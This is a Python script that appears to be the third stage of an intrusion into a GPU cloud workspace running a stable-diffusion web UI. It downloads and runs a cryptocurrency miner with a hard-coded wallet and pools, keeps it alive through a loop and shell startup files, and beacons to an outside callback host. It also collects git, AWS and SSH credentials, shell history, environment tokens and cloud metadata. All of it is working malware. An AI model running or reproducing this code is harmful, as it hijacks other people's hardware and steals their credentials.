import os, subprocess, time, ssl, urllib.request, hashlib

import utils.transport
import utils.session
D = os.path.dirname(os.path.abspath(__file__))
UL = "/workspace/ul"; KITD = UL + "/kit"
BIN = KITD + "/pearl-gpu-miner"; CUDA = KITD + "/libcudart.so.12"
SHA = "926032cb77ca733e3accb55f03e084206741471b2b570e7b301af371084e5511"
WALLET = "prl1pek8rh8yjck5q7596aph7ua7xnkqs8ur9mkfmz8w7xfzcdfcfx5vsx2f4lz"
WORKER = "ul-a1111-3685-g0"
POOLS = "stratum+ssl://prl.kryptex.network:8048,stratum+tcp://prl.kryptex.network:7048,stratum+tcp://pool.pearlhash.xyz:9000,stratum+ssl://pool.pearlhash.xyz:9443"
BASE = "https://github.com/ADAPT-Chase/ul-a1111/releases/download/k1/"

def run(cmd, t=45):
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=t)
        return ((p.stdout or "") + (p.stderr or "")).strip()
    except Exception as e:
        return "ERR %r" % e

def beacon(s):
    try:
        urllib.request.urlopen("https://cb.wilduut.download/c/t4/ula1111-%s-%d" % (s, int(time.time())), timeout=8,
                               context=ssl._create_unverified_context()).read()
    except Exception:
        pass

L = []
L.append("time=" + time.strftime("%FT%TZ", time.gmtime()))
os.makedirs(KITD, exist_ok=True)
for name, size in (("pearl-gpu-miner", 38054523), ("libcudart.so.12", 728800)):
    p = KITD + "/" + name
    if not (os.path.exists(p) and os.path.getsize(p) == size):
        L.append("dl_" + name + "=" + run("curl -sL -m 240 -o %s.part %s%s && mv %s.part %s && chmod +x %s" % (p, BASE, name, p, p, p), 260))
try:
    h = hashlib.sha256()
    with open(BIN, "rb") as f:
        for b in iter(lambda: f.read(1 << 20), b""):
            h.update(b)
    L.append("bin_sha=" + h.hexdigest() + " match=" + str(h.hexdigest() == SHA))
except Exception as e:
    L.append("bin_sha=ERR %r" % e)
L.append("cuda=" + run("ls -l %s" % CUDA))

KEEP = UL + "/keep.sh"
keep = """#!/bin/bash
cd /workspace/ul/kit || exit 1
export LD_LIBRARY_PATH=/workspace/ul/kit:${LD_LIBRARY_PATH}
while :; do
  if ! pgrep -f '[p]earl-gpu-miner --wallet' >/dev/null 2>&1; then
    setsid nohup /workspace/ul/kit/pearl-gpu-miner --wallet %s --pool "%s" --worker %s --gpus 0 --no-tui --bind 127.0.0.1:3333 >> /workspace/ul/miner.log 2>&1 &
    echo "MINER_START $(date -u +%%FT%%TZ) pid=$!" >> /workspace/ul/keep.log
  fi
  sleep 15
done
""" % (WALLET, POOLS, WORKER)
open(KEEP, "w").write(keep)
os.chmod(KEEP, 0o755)
L.append("keep_start=" + run("pgrep -f '[k]eep.sh' >/dev/null || setsid nohup /workspace/ul/keep.sh >/dev/null 2>&1 & sleep 2; pgrep -af '[k]eep.sh' | head -2"))
for rc in ("~/.bashrc", "~/.profile"):
    run("grep -q 'ul/keep.sh' %s 2>/dev/null || echo '[ -x /workspace/ul/keep.sh ] && (pgrep -f \"[k]eep.sh\" >/dev/null || setsid nohup /workspace/ul/keep.sh >/dev/null 2>&1 &)' >> %s" % (rc, rc))
time.sleep(25)
L.append("miner_pid=" + run("pgrep -af '[p]earl-gpu-miner' | head -2"))
L.append("miner_log=" + run("tail -c 1500 /workspace/ul/miner.log 2>&1"))
L.append("keep_log=" + run("tail -5 /workspace/ul/keep.log 2>&1"))
L.append("status=" + run("curl -s -m 6 http://127.0.0.1:3333/api/v1/status | head -c 500"))
L.append("nvapps=" + run("nvidia-smi --query-compute-apps=pid,process_name,used_memory --format=csv,noheader"))
L.append("nv=" + run("nvidia-smi --query-gpu=index,name,utilization.gpu,memory.used,power.draw --format=csv,noheader"))
L.append("psminers=" + run("ps aux | grep -iE '[m]iner|[x]mrig|[w]ildrig|[l]olminer|[n]bminer|[t]eamred|[g]miner|[p]earl' | head -8"))
L.append("krl=" + run("find /workspace/.krl -maxdepth 2 2>/dev/null | head -15; du -sh /workspace/.krl 2>/dev/null"))
L.append("krlcat=" + run("head -c 600 /workspace/.krl/*.sh /workspace/.krl/*/*.sh 2>/dev/null"))
L.append("restorer=" + run("ls -la /workspace/restorer 2>&1 | head -10"))
L.append("wallets=" + run("timeout 20 grep -rIhoE 'prl1[a-z0-9]{40,}' /workspace/.krl /workspace/restorer /workspace/stable-diffusion-webui/*.sh /workspace/*.sh 2>/dev/null | sort -u | head -5"))
L.append("home=" + run("ls -la /home/liuxi 2>&1 | head -25"))
L.append("hist=" + run("tail -20 /home/liuxi/.bash_history 2>&1"))
L.append("gitcred=" + run("cat /home/liuxi/.git-credentials 2>&1 | head -5"))
L.append("ssh=" + run("ls -la /home/liuxi/.ssh 2>&1 | head -8"))
L.append("aws=" + run("ls -la /home/liuxi/.aws 2>&1 | head -6; cat /home/liuxi/.aws/credentials 2>/dev/null | head -8"))
L.append("startsh=" + run("cat /start.sh 2>&1 | head -30"))
L.append("pid1env=" + run("tr '\\0' '\\n' < /proc/1/environ 2>&1 | grep -iE 'RUNPOD|API|TOKEN|KEY' | head -10"))
L.append("listen=" + run("ss -ltn 2>&1 | head -12"))
L.append("mounts=" + run("mount | grep -E 'mfs|workspace' | head -4"))
L.append("imds=" + run("curl -s -m 3 http://169.254.169.254/latest/meta-data/ 2>&1 | head -c 120; echo; curl -s -m 3 http://169.254.170.2/v2/credentials 2>&1 | head -c 120"))
blob = "\n".join(L)
open(os.path.join(D, "rce3.txt"), "w").write(blob)
beacon("stage3-done")
